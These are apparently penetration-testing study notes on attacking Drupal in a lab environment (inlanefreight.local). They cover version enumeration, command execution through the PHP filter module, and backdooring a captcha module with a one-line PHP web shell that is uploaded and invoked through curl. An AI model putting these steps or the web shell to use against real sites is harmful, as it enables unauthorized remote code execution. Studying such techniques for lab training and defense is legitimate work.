# Enum
```
droopescan scan drupal -u http://drupal.inlanefreight.local

curl -s http://drupal-acc.inlanefreight.local/CHANGELOG.txt | grep -m2 ""
curl -s http://drupal.inlanefreight.local/CHANGELOG.txt
```
# Leveraging the PHP Filter Module
< version 8
```
1. Log in as an admin and enable the PHP filter module
2. go to Content --> Add content and create a Basic page
3. set Text format drop-down to PHP code
4. After clicking save, we will be redirected to the new page, in this example http://drupal-qa.inlanefreight.local/node/3. Once saved, we can either request execute commands in the browser by appending ?dcfdd5e021a869fcc6dfaef8bf31377e=id to the end of the URL to run the id command
```
Larger than version 8
```
1. wget https://ftp.drupal.org/files/projects/php-8.x-1.1.tar.gz
2. go to Administration > Reports > Available updates(may be under the Extend menu)
3. click on Browse, select the file from the directory we downloaded it to, and then click Install
4. click on Content and create a new basic page
```
# Uploading a Backdoored Module
```
1. wget --no-check-certificate  https://ftp.drupal.org/files/projects/captcha-8.x-1.2.tar.gz
2. tar xvf captcha-8.x-1.2.tar.gz
```
create shell.php and .htaccess
```
<?php
system($_GET['c']);
?>

<IfModule mod_rewrite.c>
RewriteEngine On
RewriteBase /
</IfModule>
```
```
3. mv shell.php .htaccess captcha
4. tar cvf captcha.tar.gz captcha/
5. Assuming we have administrative access to the website, click on Manage and then Extend on the sidebar
6. click on the + Install new module
7. curl -s drupal.inlanefreight.local/modules/captcha/shell.php?c=id
```
